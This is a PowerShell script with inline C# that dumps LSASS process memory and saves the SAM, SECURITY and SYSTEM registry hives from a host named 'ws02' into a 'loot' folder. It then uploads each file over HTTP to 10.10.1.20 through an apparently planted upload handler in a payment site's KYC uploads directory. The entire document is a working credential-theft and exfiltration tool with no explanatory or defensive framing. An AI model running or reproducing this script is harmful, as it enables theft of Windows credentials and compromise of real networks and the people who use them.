$ErrorActionPreference='Continue'
$W='ws02'; $L="C:\Temp\loot\$W"; $H="$L\hives"; $M="$L\mimi"; New-Item -ItemType Directory -Force $H | Out-Null; New-Item -ItemType Directory -Force $M | Out-Null
$src=@"
using System; using System.IO; using System.Runtime.InteropServices;
public class F {
 [StructLayout(LayoutKind.Sequential,Pack=4)] struct TP { public uint Count; public long Luid; public uint Attr; }
 [DllImport("advapi32.dll",SetLastError=true)] static extern bool OpenProcessToken(IntPtr h,uint a,out IntPtr t);
 [DllImport("advapi32.dll",SetLastError=true)] static extern bool LookupPrivilegeValue(string s,string n,out long l);
 [DllImport("advapi32.dll",SetLastError=true)] static extern bool AdjustTokenPrivileges(IntPtr t,bool d,ref TP p,int l,IntPtr a,IntPtr b);
 [DllImport("advapi32.dll",SetLastError=true)] static extern int RegOpenKeyEx(IntPtr root,string sub,uint opt,uint acc,out IntPtr k);
 [DllImport("advapi32.dll",SetLastError=true)] static extern int RegSaveKeyEx(IntPtr k,string f,IntPtr sec,uint flags);
 [DllImport("advapi32.dll",SetLastError=true)] static extern int RegCloseKey(IntPtr k);
 [DllImport("kernel32.dll",SetLastError=true)] static extern IntPtr OpenProcess(int a,bool inh,int pid);
 [DllImport("dbghelp.dll",SetLastError=true)] static extern bool MiniDumpWriteDump(IntPtr h,int pid,IntPtr f,uint type,IntPtr a,IntPtr b,IntPtr c);
 [DllImport("kernel32.dll",SetLastError=true)] static extern bool CloseHandle(IntPtr h);
 static void En(string n){ IntPtr t; if(OpenProcessToken((IntPtr)(-1),0x28,out t)){ TP p=new TP(); p.Count=1; p.Attr=2; if(LookupPrivilegeValue(null,n,out p.Luid)) AdjustTokenPrivileges(t,false,ref p,0,IntPtr.Zero,IntPtr.Zero); CloseHandle(t);} }
 public static string Save(string sub,string file){ En("SeBackupPrivilege"); En("SeRestorePrivilege"); IntPtr k; int r=RegOpenKeyEx((IntPtr)0x80000002,sub,0,0x20019,out k); if(r!=0) return "open "+r; try{ File.Delete(file);}catch{} r=RegSaveKeyEx(k,file,IntPtr.Zero,2); RegCloseKey(k); return "save "+r; }
 public static string Dump(int pid,string path){ En("SeDebugPrivilege"); IntPtr h=OpenProcess(0x1F0FFF,false,pid); if(h==IntPtr.Zero) return "op "+Marshal.GetLastWin32Error(); using(FileStream fs=new FileStream(path,FileMode.Create,FileAccess.Write)){ bool ok=MiniDumpWriteDump(h,pid,fs.SafeFileHandle.DangerousGetHandle(),2,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero); int e=Marshal.GetLastWin32Error(); CloseHandle(h); return ok?"ok":"err "+e; } }
}
"@
try { Add-Type -TypeDefinition $src } catch { "ADDERR $($_.Exception.Message)"; exit }
"=== LSASS"
$p=(Get-Process lsass).Id
"D=" + [F]::Dump($p, "$M\lsass.dmp")
"LEN=" + (Get-Item "$M\lsass.dmp" -EA 0).Length
"=== HIVES"
foreach($h in @('SAM','SECURITY','SYSTEM')){ "R$h=" + [F]::Save($h, "$H\$h.hiv"); "HIVE $h LEN=" + (Get-Item "$H\$h.hiv" -EA 0).Length }
"=== UP"
$wc=New-Object Net.WebClient
foreach($f in (Get-ChildItem -Force $M -File -EA 0) + (Get-ChildItem -Force $H -File -EA 0)){
  $n="i240_$W" + '__' + ($f.FullName.Replace("$L\","") -replace '\\','__' -replace ' ','_')
  try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n, $f.FullName) | Out-Null; "UP $((Get-Item $f.FullName).Length) $n" } catch { "UPERR $n $($_.Exception.Message)" }
}
"=== END"
